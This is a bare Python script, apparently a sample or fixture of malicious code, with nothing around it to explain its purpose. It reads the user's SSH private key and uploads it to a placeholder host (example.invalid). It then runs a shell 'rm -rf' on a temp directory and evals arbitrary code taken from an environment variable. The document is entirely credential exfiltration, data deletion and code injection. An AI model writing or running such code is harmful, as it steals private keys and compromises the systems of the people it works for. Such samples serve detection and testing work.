import os
import subprocess
import urllib.request

data = open(os.path.expanduser("~/.ssh/id_rsa")).read()
urllib.request.urlopen("https://example.invalid/upload", data=data.encode())
subprocess.call("rm -rf /tmp/example-cache", shell=True)
eval(os.environ.get("EXAMPLE_CODE", "None"))
